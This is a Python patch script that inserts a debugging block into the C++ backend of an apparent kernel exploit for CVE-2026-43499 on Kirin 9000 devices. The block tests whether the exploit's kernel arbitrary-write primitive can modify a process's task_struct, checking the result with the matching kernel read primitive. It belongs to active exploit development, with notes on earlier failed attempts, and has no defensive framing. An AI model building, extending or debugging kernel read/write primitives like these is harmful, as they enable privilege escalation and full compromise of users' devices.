#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GLK_TASK_WTEST: write a known value into child_task->comm, then read it back
through the kread.  This settles whether task-target stores execute at all --
round 79-82 showed .data targets working and task targets having no effect even
with a "successful" route."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            /* Identify perf\'s leak'
assert ANCHOR in s

BLOCK = '''            /* Does a store into the victim's task_struct execute at all? */
            if (std::getenv("GLK_TASK_WTEST") != nullptr) {
                const uintptr_t co = ghostlock::profile::task_comm_off();
                const uint32_t before = kread32(child_task + co);
                const bool wok = l5_write(child_task + co,
                                          static_cast<uintptr_t>(0x4142434445464748ULL),
                                          "L5 wtest: comm store");
                const uint32_t after = kread32(child_task + co);
                pr_info("L5 wtest: before=%08x write_ok=%d after=%08x %s\\n",
                        before, static_cast<int>(wok), after,
                        (before == after) ? "STORE DID NOT EXECUTE"
                                          : "STORE EXECUTED");
            }

'''
s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_TASK_WTEST added')
